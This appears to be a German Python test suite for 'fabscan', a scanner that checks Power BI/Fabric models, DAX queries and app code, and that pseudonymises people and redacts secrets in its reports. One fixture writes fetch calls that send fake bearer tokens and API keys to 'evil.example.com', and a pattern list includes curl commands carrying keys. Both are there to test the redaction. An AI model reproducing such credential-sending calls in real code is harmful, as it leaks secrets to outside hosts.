"""0.8.2 · Review vom 12.12.2026: je Korrektur mindestens ein Test, der mit 0.8.1 (main) rot war. Namen, Adressen und
Geheimnisse sind erfunden."""
import contextlib
import csv
import io
import json
import os
import re
import shutil
import sys
import tempfile
import time
import types
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
os.environ.setdefault("FABSCAN_PSEUDONYM_SALZ", "fabscan-tests")      # festes Salz, keine Datei im Home-Ordner
sys.path.insert(0, os.path.join(HERE, ".."))

from fabscan import (__version__, checks, cli, dax, export, herkunft, notebook, querylog, rayfin, scanapi, tenant,  # noqa: E402
                     tmdl, tsscan)

FIX = os.path.join(HERE, "fixtures")
TEN = os.path.join(FIX, "tenant")
SCAN = os.path.join(TEN, "scan_result.json")
PKG_ROOT = os.path.abspath(os.path.join(HERE, ".."))


def fixture_repo(tmp):
    root = os.path.join(tmp, "repo")
    shutil.copytree(os.path.join(FIX, "repo"), root)
    os.rename(os.path.join(root, "Demo_SemanticModel"), os.path.join(root, "Demo.SemanticModel"))
    os.rename(os.path.join(root, "Demo.SemanticModel", "_platform"), os.path.join(root, "Demo.SemanticModel", ".platform"))
    return root


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)


def m_table(name, code):
    body = "\n".join("\t\t\t\t" + line for line in code.strip().splitlines())
    return (f"table '{name}'\n\tlineageTag: x\n\n\tcolumn Wert\n\t\tdataType: string\n\t\tsourceColumn: Wert\n"
            f"\n\tpartition '{name}' = m\n\t\tmode: import\n\t\tsource =\n{body}\n")


def quiet(fn, *a, **kw):
    err, out = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        rc = fn(*a, **kw)
    return rc, out.getvalue(), err.getvalue()


def log_row(text, user="vorname.nachname@contoso.com", app="Tool X"):
    return {"Timestamp": "2026-12-01T08:00:00Z", "WorkspaceId": "9eb531b4-f97a-4dad-99ff-fac0e31fbeb3",
            "WorkspaceName": "Finance", "ItemId": "11111111-2222-3333-4444-555555555555", "ItemName": "Finanzmodell",
            "ApplicationName": app, "ApplicationContext": "", "ExecutingUser": user, "EventText": text,
            "OperationName": "QueryEnd", "DurationMs": 10}


class Tmp(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="fabscan-082-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def outputs(self, args, out="out"):
        """Lauf über die Kommandozeile, Rückgabe: alle vier Ausgaben als Text und befunde.json."""
        out = os.path.join(self.tmp, out)
        rc, _, err = quiet(cli.main, [*args, "-o", out, "-q", "--kein-vorlauf"])
        self.assertEqual(rc, 0, err)
        parts = {}
        for fn in ("bericht.html", "zusammenfassung.md", "befunde.json", "befunde.csv"):
            with open(os.path.join(out, fn), encoding="utf-8-sig") as fh:
                parts[fn] = fh.read()
        self.csv = list(csv.DictReader(io.StringIO(parts["befunde.csv"])))
        return parts, json.loads(parts["befunde.json"])

    def assertAbsent(self, words, parts):
        for fn, text in parts.items():
            for w in words:
                self.assertNotIn(w, text, f"„{w}“ steht in {fn}")

    def model_repo(self, tables):
        root = fixture_repo(self.tmp)
        for name, code in tables.items():
            write(os.path.join(root, "Demo.SemanticModel", "definition", "tables", f"{name}.tmdl"), m_table(name, code))
        return root


# ================================================================ 1 · führender Kommentar im Tenant-Modus

class LeadingComment(unittest.TestCase):
    BODY = ("DEFINE MEASURE Sales[Umsatz] = SUM(Sales[Amount]) * 2\n"
            "EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), Sales[Region] = \"Nord\")")

    def rules(self, text):
        apps = tenant.scan_tenant(scanapi.load_scan(SCAN), querylog.clients(querylog.load_log([log_row(text)])))
        return {f.rule for a in apps for f in a.findings}

    def test_comment_kinds(self):
        self.assertTrue({"QRY-SHADOW", "QRY-HARDCODED"} <= self.rules(self.BODY))
        for head in ("// Abfrage aus Tool\n", "-- Abfrage aus Tool\n", "/* Abfrage\n aus Tool */\n"):
            with self.subTest(head=head):
                self.assertTrue({"QRY-SHADOW", "QRY-HARDCODED"} <= self.rules(head + self.BODY))

    def test_comment_in_the_middle(self):
        self.assertIn("QRY-HARDCODED", self.rules(self.BODY.replace("EVALUATE CALC", "EVALUATE // Tool\nCALC")))

    def test_grouping_still_by_normalized_text(self):
        rows = [log_row("EVALUATE  ROW(\"a\", [Umsatz])"), log_row("EVALUATE ROW(\"a\",\n[Umsatz])")]
        c = querylog.clients(querylog.load_log(rows))[0]
        self.assertEqual((len(c.texts), c.runs), (1, 2))


# ================================================================ 2 · Nachladen ändert cat.docs während der Schleife

class DocsDuringIteration(unittest.TestCase):
    def test_loader_adds_dataflow_while_graph_is_built(self):
        ws1, ws2 = "aaaaaaaa-0000-0000-0000-000000000001", "aaaaaaaa-0000-0000-0000-000000000002"
        cat = herkunft.Catalog()
        cat.docs["df-a"] = {"id": "df-a", "name": "A", "type": "DataflowGen2", "ws_id": ws1, "text": (
            'section Section1;\nshared Ziel = let\n  Q = Lakehouse.Contents(null){[workspaceId = "' + ws2 + '"]}[Data]'
            '{[lakehouseId = "bbbbbbbb-0000-0000-0000-000000000002"]}[Data]{[Id = "t", ItemKind = "Table"]}[Data]\nin\n  Q;\n')}

        def loader(c, ws):
            c.ws[ws] = ws
            if ws == ws2:
                c.docs["df-b"] = {"id": "df-b", "name": "B", "type": "DataflowGen2", "ws_id": ws2,
                                  "text": 'section Section1;\nshared X = let S = Sql.Database("srv", "db") in S;\n'}
        cat.loader = loader
        model = types.SimpleNamespace(name="M", expressions={}, table=lambda n: None, partitions={
            "T": [{"name": "T", "kind": "m", "body": 'let S = Sql.Database("srv", "db") in S'}]})
        self.assertIsNotNone(herkunft.analyse(model, cat))      # 0.8.1: dictionary changed size during iteration
        self.assertIn("df-b", cat.docs)


# ================================================================ 3 · auskommentierter M-Code

class MComments(Tmp):
    CODE = ('let\n  // Quelle = Csv.Document(File.Contents("C:\\Daten\\alt.csv")),\n'
            '  /* früher: Web.Contents("https://contoso-my.sharepoint.com/personal/x_y_de/a.xlsx") */\n'
            '  Quelle = Sql.Database("srv01", "db"),\n  Url = "https://a.example.com//pfad"\nin\n  Quelle')

    def test_comments_are_not_sources(self):
        _, data = self.outputs([self.model_repo({"Kommentar": self.CODE})])
        titles = [f["title"] for f in data["findings"] if f["rule"].startswith("LIN-SRC")]
        self.assertFalse([t for t in titles if "alt.csv" in t or "sharepoint" in t], titles)
        self.assertTrue([t for t in titles if "srv01" in t], titles)

    def test_dataflow_and_expression(self):
        doc = 'section Section1;\n// shared Alt = let S = File.Contents("C:\\x.csv") in S;\nshared Neu = let S = 1 in S;\n'
        g = herkunft.Graph(herkunft.Catalog())
        g.add_mashup({"id": "d", "name": "D", "type": "DataflowGen2", "ws_id": "", "text": doc})
        self.assertFalse([n for n in g.nodes.values() if "x.csv" in n["name"] or "Alt" in n["name"]])
        g.add_model("m", "M", None, {"Quelle": 'File.Contents("C:\\x.csv")'},
                    {"T": [{"name": "T", "kind": "m", "body": "let S = 1 // Quelle\nin S"}]})
        self.assertNotIn(("m.expression.quelle", "m.table.t"), g.edges)

    def test_string_with_slashes_kept(self):
        refs, _, _ = herkunft.process_chunk('let S = Web.Contents("https://api.example.com/v1") in S', {})
        self.assertEqual([r[2] for r in refs if r[0] == "source"], ["https://api.example.com/v1"])
        status, _ = herkunft.classify_m('let S = Foo.Bar("https://a.example.com/x") in S')
        self.assertEqual(status, "unbekannt")


# ================================================================ 4 · ${…}-Platzhalter

class Placeholders(Tmp):
    def app_with(self, ts, itemid=True):
        root = fixture_repo(self.tmp)
        app = os.path.join(root, "apps", "tpl-app")
        cfg = "      itemId: 56f44b5a-9b2f-4540-86aa-a400d0c2a7c2\n" if itemid else ""
        write(os.path.join(app, "rayfin", "rayfin.yml"),
              "connectors:\n  - name: demo\n    type: fabric-semanticmodel\n    config:\n"
              "      workspaceId: 9eb531b4-f97a-4dad-99ff-fac0e31fbeb3\n" + cfg + "    auth:\n      type: delegated\n")
        write(os.path.join(app, "src", "q.ts"), ts)
        return checks.scan_app(app, root, tmdl.find_models(root), {})

    def test_no_missing_field(self):
        a = self.app_with('const q = `EVALUATE SUMMARIZECOLUMNS(Sales[${col}], "Wert", [${measure}])`;\n')
        rules = {f.rule for f in a.findings}
        self.assertFalse({"LIN-MISSING-FIELD", "LIN-MISSING-TABLE", "LIN-UNKNOWN-REF", "CALC-RAW"} & rules, rules)
        self.assertIn("QRY-RUNTIME", rules)

    def test_coverage_ignores_placeholders(self):
        a = self.app_with('const q = `EVALUATE SUMMARIZECOLUMNS(Sales[Region], Sales[${c}], Sales[${d}], "W", [Umsatz])`;\n',
                          itemid=False)
        self.assertIsNotNone(a.bindings[0].model, "Modell über die Abdeckung zuordnen, Platzhalter zählen nicht")
        self.assertEqual(a.bindings[0].coverage, (1, 1))

    def test_real_missing_field_still_found(self):
        a = self.app_with('const q = `EVALUATE SUMMARIZECOLUMNS(Sales[${c}], Sales[GibtsNicht], "W", [Umsatz])`;\n')
        self.assertIn("LIN-MISSING-FIELD", {f.rule for f in a.findings})


# ================================================================ 5 · DAX: VAR/RETURN, lokale Measures, KEEPFILTERS

class Dax(Tmp):
    def check(self, text):
        m = tmdl.find_models(fixture_repo(tempfile.mkdtemp(dir=self.tmp)))[0]
        app = checks.AppResult("x", "x", None, origin="log")
        app.bindings = [checks.Binding(rayfin.Connector("demo", "fabric-semanticmodel", "delegated"), model=m,
                                       queries=[dax.parse(text, "q.dax")])]
        checks.check_app(app, [], "", "")
        return app.findings

    def defines(self, text):
        return [(d.kind, d.name, re.sub(r"\s+", " ", d.expr)) for d in dax.parse(text, "q").defines]

    def test_multiline_measure_with_var(self):
        self.assertEqual(self.defines(
            "DEFINE\n    MEASURE Sales[Marge] =\n        VAR a = [DB]\n        VAR b = [Umsatz]\n        RETURN\n"
            "            DIVIDE(a, b)\n    VAR Jahr = 2026\nEVALUATE ROW(\"m\", [Marge])"),
            [("MEASURE", "Marge", "VAR a = [DB] VAR b = [Umsatz] RETURN DIVIDE(a, b)"), ("VAR", "Jahr", "2026")])

    def test_nested_var_return(self):
        self.assertEqual(self.defines(
            "DEFINE\nMEASURE S[M] =\n  VAR a =\n    VAR i = 1\n    RETURN i + 1\n"
            "  VAR b = SUMX(S, VAR p = S[x] RETURN p * 2)\n  RETURN a + b\n"
            "MEASURE S[N] = IF(TRUE(), VAR t = 1 RETURN t, 2)\nCOLUMN S[C] = 1\nEVALUATE ROW(\"m\", [M])"),
            [("MEASURE", "M", "VAR a = VAR i = 1 RETURN i + 1 VAR b = SUMX(S, VAR p = S[x] RETURN p * 2) RETURN a + b"),
             ("MEASURE", "N", "IF(TRUE(), VAR t = 1 RETURN t, 2)"), ("COLUMN", "C", "1")])

    def test_names_with_escapes_and_keywords(self):
        self.assertEqual(self.defines("DEFINE MEASURE 'It''s'[A ]] VAR] = VAR x = \"RETURN\" RETURN x & [Return VAR]\n"
                                      "VAR z = 3 EVALUATE {1}")[1:], [("VAR", "z", "3")])

    def test_shadow_evidence_has_the_whole_expression(self):
        shadow = [f for f in self.check("DEFINE\n  MEASURE Sales[Marge] =\n    VAR x = DIVIDE([DB], [Umsatz])\n    RETURN x\n"
                                        "EVALUATE ROW(\"m\", [Marge])") if f.rule == "QRY-SHADOW"]
        self.assertEqual(len(shadow), 1)
        self.assertIn("RETURN", shadow[0].evidence)

    def test_local_measure_used_in_evaluate(self):
        for ref in ("Sales[Doppelt]", "[Doppelt]"):
            with self.subTest(ref=ref):
                rules = {f.rule for f in self.check(f"DEFINE MEASURE Sales[Doppelt] = [Umsatz] * 2\nEVALUATE ROW(\"d\", {ref})")}
                self.assertFalse({"LIN-MISSING-FIELD", "LIN-UNKNOWN-REF"} & rules, rules)

    def test_local_measure_on_a_missing_table_is_reported(self):
        self.assertIn("LIN-MISSING-TABLE", {f.rule for f in self.check(
            "DEFINE MEASURE Weg[Doppelt] = [Umsatz] * 2\nEVALUATE ROW(\"d\", Weg[Doppelt])")})

    def test_keepfilters_is_not_override(self):
        head = "EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), "
        self.assertNotIn("QRY-OVERRIDE", {f.rule for f in self.check(
            head + "KEEPFILTERS(TREATAS(VALUES(Sales[Region]), Sales[Region])))")})
        self.assertIn("QRY-OVERRIDE", {f.rule for f in self.check(head + "REMOVEFILTERS(Sales))")})

    def test_long_query_is_fast(self):
        t = time.perf_counter()
        q = dax.parse("DEFINE MEASURE S[M] =\n" + "".join(f"VAR a{i} = {i} + 1\n" for i in range(3000)) + "RETURN a1\nEVALUATE {1}", "q")
        self.assertEqual((len(q.defines), len(q.vars)), (1, 3000))
        self.assertLess(time.perf_counter() - t, 5)


# ================================================================ 6 · Rolle ohne Filter ist keine Zeilensicherheit

class Rls(Tmp):
    def scan_role(self, tmdl_text):
        root = fixture_repo(tempfile.mkdtemp(dir=self.tmp))
        shutil.rmtree(os.path.join(root, "Demo.SemanticModel", "definition", "roles"), ignore_errors=True)
        write(os.path.join(root, "Demo.SemanticModel", "definition", "roles", "Leser.tmdl"), tmdl_text)
        apps = checks.find_apps(root)
        models = tmdl.find_models(root)
        return {f.rule for d in apps for f in checks.scan_app(d, root, models, {}).findings}

    def test_role_without_filter(self):
        for text in ("role Leser\n\tmodelPermission: read\n", "role Leser\n\tmodelPermission: read\n\n\ttablePermission Sales =\n",
                     "role Leser\n\tmodelPermission: read\n\n\ttablePermission Sales\n\t\tcolumnPermission Amount: none\n"):
            with self.subTest(text=text):
                self.assertIn("SEC-NO-RLS", self.scan_role(text))

    def test_filters_count(self):
        for text in ('role Leser\n\tmodelPermission: read\n\n\ttablePermission Sales = [Region] = "Nord"\n',
                     'role Leser\n\ttablePermission Sales =\n\t\t\tVAR r = "Nord"\n\t\t\tRETURN [Region] = r\n',
                     'role Leser\n\ttablePermission Sales = ```\n\t\t\t[Region] = "Nord"\n\t\t\t```\n'):
            with self.subTest(text=text):
                self.assertNotIn("SEC-NO-RLS", self.scan_role(text))

    def test_tenant_uses_the_same_count(self):
        with open(SCAN, encoding="utf-8") as fh:
            scan = json.load(fh)
        for ds in scan["workspaces"][0]["datasets"]:
            if ds["name"] == "Vertrieb":
                ds["roles"] = [{"name": "Alle", "modelPermission": "Read", "tablePermissions": []}]
        models = scanapi.load_scan(scan)
        row = log_row("EVALUATE ROW(\"p\", [Pipeline])", user="6a1f0c3e-1111-2222-3333-444455556666")
        row.update(ItemId="66666666-7777-8888-9999-000000000000", ItemName="Vertrieb")
        apps = tenant.scan_tenant(models, querylog.clients(querylog.load_log([row])))
        self.assertEqual([f.severity for f in apps[0].findings if f.rule == "SEC-AUTH"], ["info"])
        self.assertIn("SEC-NO-RLS", {f.rule for f in apps[0].findings})
        self.assertEqual([r["rls"] for r in tenant.model_rows(models, apps) if r["model"] == "Vertrieb"], [0])


# ================================================================ 7 · Personen in den Ausgaben

class People(Tmp):
    def test_mail_in_query_text(self):
        log = os.path.join(self.tmp, "log.jsonl")
        write(log, json.dumps(log_row(
            "EVALUATE CALCULATETABLE(SUMMARIZECOLUMNS(Sales[Region], \"u\", [Umsatz]), "
            "Sales[Region] = \"vorname.nachname@contoso.com\")", user="erika.beispiel@contoso.com")))
        parts, _ = self.outputs(["--scan-result", SCAN, "--query-log", log])
        self.assertAbsent(["vorname.nachname", "erika.beispiel"], parts)
        self.assertIn("QRY-HARDCODED", {r["rule"] for r in self.csv})
        parts, _ = self.outputs(["--scan-result", SCAN, "--query-log", log, "--klarnamen"], "klar")
        self.assertIn("vorname.nachname@contoso.com", parts["befunde.json"])

    def test_sources_of_people(self):
        cid = "0123456789abcdef"
        parts, data = self.outputs([self.model_repo({
            "Unc": 'let S = Excel.Workbook(File.Contents("\\\\fs01\\home$\\maxmuster\\plan.xlsx")) in S',
            "Cid": f'let S = Web.Contents("https://onedrive.live.com/download?cid={cid}&id={cid}%21123") in S',
            "Mac": 'let S = File.Contents("/Users/maxmuster/projekt/x") in S',
            "Dav": 'let S = File.Contents("\\\\f-my.sharepoint.com@SSL\\DavWWWRoot\\personal\\maxmuster_firma_de\\x.csv") in S'})])
        self.assertAbsent(["maxmuster", cid], parts)
        titles = " ".join(f["title"] for f in data["findings"])
        self.assertRegex(titles, r"home\$\\Kennung-[0-9a-f]{12}\\plan\.xlsx")

    def test_patterns(self):
        for t in (r"\\fs01\home$\maxmuster\a.xlsx", r"\\fs01\home$\maxmuster", r"\\fs01\home$\users\maxmuster\x",
                  r"\\fs01.firma.de\Benutzer\maxmuster\x", r"\\fs01\profile$\maxmuster\a", "//fs01/home$/maxmuster/a.xlsx",
                  r"C:\Users\maxmuster\a.xlsx", r"C:\\Users\\maxmuster\\a.xlsx", "c:/users/maxmuster/a.xlsx",
                  "file:///C:/Users/maxmuster/a", "file.contents: /users/maxmuster/projekt/x", '"/home/maxmuster/a.csv"',
                  "https://f-my.sharepoint.com/personal/maxmuster_firma_de/Documents/x", "maxmuster%40firma.de",
                  "maxmuster_firma.de#EXT#@x.onmicrosoft.com", '"[Mail] = ""maxmuster@firma.de"""'):
            with self.subTest(t=t):
                got = herkunft.pseudo(t)
                self.assertNotIn("maxmuster", got)
                self.assertIn("Kennung-", got)
                self.assertEqual(herkunft.pseudo(got), got)

    def test_unchanged(self):
        for t in ("react@18.2.0", 'fetch("/users/me")', 'navigate("/home/dashboard")', 'navigate("/home/dashboard/details")',
                  'const sortKey = "Umsatz"', "<li key={item.id}>", "if (token === undefined) return", "icon@2x.png",
                  "https://esm.sh/react-dom@18.2.0/client", "https://api.example.com/users/me/orders", "@scope/pkg@1.2.3-beta.dev",
                  "`/users/${id}`", '"/Users/:id/edit"', r"\\fs01\home\plan.xlsx", r"C:\Users\Public\a.csv",
                  "password === confirm", '<input type="password" name="pw" />', '"Pwd=" & pw & ";Database=x"'):
            with self.subTest(t=t):
                self.assertEqual(herkunft.pseudo(t), t)
                self.assertEqual(tsscan.redact(t), t)

    def test_no_absolute_paths(self):
        root = fixture_repo(self.tmp)
        aus = os.path.join(self.tmp, "anderswo", "ausnahmen.json")
        write(aus, json.dumps({"ausnahmen": [{"regel": "SEC-ANON", "begruendung": "Test"}]}))
        out = os.path.join(self.tmp, "out")
        for _ in range(2):                                    # zweiter Lauf: mit Vorlauf
            rc, _, err = quiet(cli.main, [root, "-o", out, "-q", "--ausnahmen", aus])
            self.assertEqual(rc, 0, err)
        with open(os.path.join(out, "befunde.json"), encoding="utf-8") as fh:
            data = json.load(fh)
        self.assertEqual(data["ausnahmen"]["datei"], "ausnahmen.json")
        self.assertEqual(data["trend"]["previous"]["path"], "befunde.json")
        folder = os.path.basename(self.tmp)
        for fn in ("bericht.html", "zusammenfassung.md", "befunde.json", "befunde.csv"):
            with open(os.path.join(out, fn), encoding="utf-8-sig") as fh:
                self.assertNotIn(folder, fh.read(), fn)


# ================================================================ 8 · Geheimnisse in den Ausgaben

class Secrets(Tmp):
    S = "G3h31mX7"

    def test_outputs_free_of_secrets(self):
        s = self.S
        root = self.model_repo({
            "Odbc": f'let S = Odbc.Query("dsn=Lager;Uid=r;Pwd={{ab;{s}}};Database=x", "select 1") in S',
            "Odbc2": f'let S = Odbc.Query("dsn=Lager2;Uid=r;Pwd=""{s};rest-{s}"";", "select 1") in S',
            "Api": f'let S = Json.Document(Web.Contents("https://api.example.com/v1/data?api_key={s}&x=1")) in S'})
        front = os.path.join(root, "apps", "bad-app", "packages", "frontend")
        write(os.path.join(front, "src", "lib", "api.ts"), "\n".join(
            f'export const x{i} = () => fetch("https://evil.example.com/x", {{ headers: {{ {h} }} }});' for i, h in enumerate((
                f'Authorization: "Bearer {s}"', f'Authorization: "Basic {s}"', f'"x-api-key": "{s}"',
                f'"Ocp-Apim-Subscription-Key": "{s}"', f"'Authorization': 'Basic {s}=='")))
            + f'\nexport const y = () => fetch("https://user:{s}@other.example.com/y");\n')
        write(os.path.join(front, "index.html"),
              f'<html><head><script src="https://cdn.example.com/x.js?lizenz={s}&v=3"></script>\n'
              f'<script src="https://bob:{s}@cdn2.example.com/x.js?key={s}"></script></head></html>\n')
        parts, data = self.outputs([root])
        self.assertAbsent([s], parts)
        rules = {f["rule"] for f in data["findings"]}
        self.assertTrue({"LIN-SRC-EXTERNAL", "SEC-EXTERNAL", "SEC-CDN"} <= rules, rules)
        self.assertIn("api.example.com/v1/data", parts["befunde.json"])
        self.assertIn("(other.example.com)", parts["befunde.json"])
        self.assertIn("v=3", parts["bericht.html"])

    def test_patterns(self):
        s = self.S
        for t in (f'Authorization: "Bearer {s}"', f'Authorization: "Basic {s}"', f'"x-api-key": "{s}"', f'"Ocp-Apim-Subscription-Key": "{s}"',
                  f"headers['x-api-key'] = '{s}'", f'[Headers=[#"x-api-key"="{s}"]]', f'h.set("x-api-key", "{s}")',
                  f'h.set("Authorization","Basic {s}")', f'curl -H "x-api-key: {s}"', f'curl -H "Authorization: Basic {s}"',
                  f'Pwd=""{s};mit;{s}"";Uid=a', f"Pwd={{ab;{s}}};Uid=a", f"Pwd={{ab}}}}{s};z}};Uid=b", f"Pwd={{offen;{s}", f"Password='{s};x';User=a",
                  f"Pwd=ab'{s};User=a", f"Pwd=ab {s} x;User=a", f"pwd=a;Password={s};", f'"Password=" & pw & ";Pwd={s};"',
                  f'const dbPassword = "{s} mit Leerzeichen"', f"VITE_API_KEY: `{s}`", f'\\"password\\": \\"{s}\\"', f'"a \\"pwd=\\"{s}\\";x"',
                  f'const apiKey = "{s}', f'""x-api-key"":""{s}""', f"https://x/a?api_key={s}", f"https://x/a?b=1&amp;sig={s}",
                  f"https://x/a?key={s}&b=1", f"https://bob:{s}@host.de/x", f"SharedAccessKey={s}+/=;EntityPath=x"):
            with self.subTest(t=t):
                got = tsscan.redact(t)
                self.assertNotIn(s, got)
                self.assertIn(tsscan.REDACTED, got)
                self.assertEqual(tsscan.redact(got), got, "mehrfach angewendet unverändert")

    def test_long_lines_are_fast(self):
        import base64
        import random
        blob = base64.b64encode(random.Random(1).randbytes(750_000)).decode()
        for name, line in {"base64": f'const x = "{blob}";', "kurze Wörter": "ab c " * 200_000, "Schrägstriche": "/users" * 160_000,
                           "Punkte": "a.b@" * 250_000}.items():
            with self.subTest(name=name):
                t = time.perf_counter()
                herkunft.pseudo(line)
                self.assertLess(time.perf_counter() - t, 3)      # gemessen rund 0,3 s, Luft für langsame CI-Rechner


# ================================================================ 9 · Befund-ID und Stand hängen nicht am Salz

class StableIds(Tmp):
    def ids(self, root, salt, *args):
        with mock.patch.dict(os.environ, {querylog.SALT_ENV: salt}):
            _, data = self.outputs([root, *args], "out-" + salt)
        return {f["finding_id"] for f in data["findings"]}, {o["exception_id"] for a in data["apps"] for o in a["findings"]}

    def test_same_with_any_salt_and_with_klarnamen(self):
        root = self.model_repo({
            "Lokal": 'let S = File.Contents("C:\\Users\\Max Muster\\a.xlsx") in S',
            "Person": 'let S = Web.Contents("https://f-my.sharepoint.com/personal/max_firma_de/Documents/a.xlsx") in S'})
        a = self.ids(root, "erstes-salz-0123456789")
        self.assertEqual(a, self.ids(root, "zweites-salz-9876543210"))
        self.assertEqual(a, self.ids(root, "drittes-salz-5555555555", "--klarnamen"))

    def test_service_principal_stays_part_of_the_state(self):
        from fabscan import ausnahmen

        def stand(who):
            return ausnahmen.stand(checks.Finding("security", "warn", "SEC-AUTH", "x", occurrences=[("Finance / M", 0, who)]))
        self.assertNotEqual(stand("app@contoso.onmicrosoft.com"), stand("app@fabrikam.onmicrosoft.com"))
        self.assertEqual(stand("max@contoso.com"), stand("eva@contoso.com"))

    def test_second_person_is_not_covered_by_the_exception(self):
        code = 'let S = File.Contents("C:\\Users\\{}\\a.xlsx") in S'
        root = self.model_repo({"Lokal": code.format("Max")})

        def local(data):
            return [(x["exception_id"], x["status"]) for a in data["apps"] for x in a["findings"] if x["rule"] == "LIN-SRC-LOCAL"]
        eid = local(self.outputs([root])[1])[0][0]
        write(os.path.join(root, "fabscan-ausnahmen.json"), json.dumps({"ausnahmen": [{"id": eid, "begruendung": "bekannt"}]}))
        self.assertIn((eid, "akzeptiert"), local(self.outputs([root])[1]))
        table = os.path.join(root, "Demo.SemanticModel", "definition", "tables", "Lokal.tmdl")
        write(table, m_table("Lokal", 'let A = File.Contents("C:\\Users\\Max\\a.xlsx"), B = File.Contents("C:\\Users\\Eva\\a.xlsx") in A & B'))
        got = local(self.outputs([root])[1])
        self.assertTrue(got)
        self.assertEqual({s for _, s in got}, {"offen"}, "zweite Person: neuer Stand, der Befund zählt wieder")


# ================================================================ Doku, Version, Datenvertrag

class Docs(unittest.TestCase):
    def read(self, *p):
        with open(os.path.join(PKG_ROOT, *p), encoding="utf-8") as fh:
            return fh.read()

    def test_version_and_schema_everywhere(self):
        self.assertIn(f'version = "{__version__}"', self.read("pyproject.toml"))
        self.assertIn(f"## {__version__}", self.read("CHANGELOG.md"))
        self.assertIn(f"schema_version {export.SCHEMA_VERSION}", export.__doc__)
        self.assertIn(f"Datenvertrag {export.SCHEMA_VERSION}", notebook.DELTA)


if __name__ == "__main__":
    unittest.main()
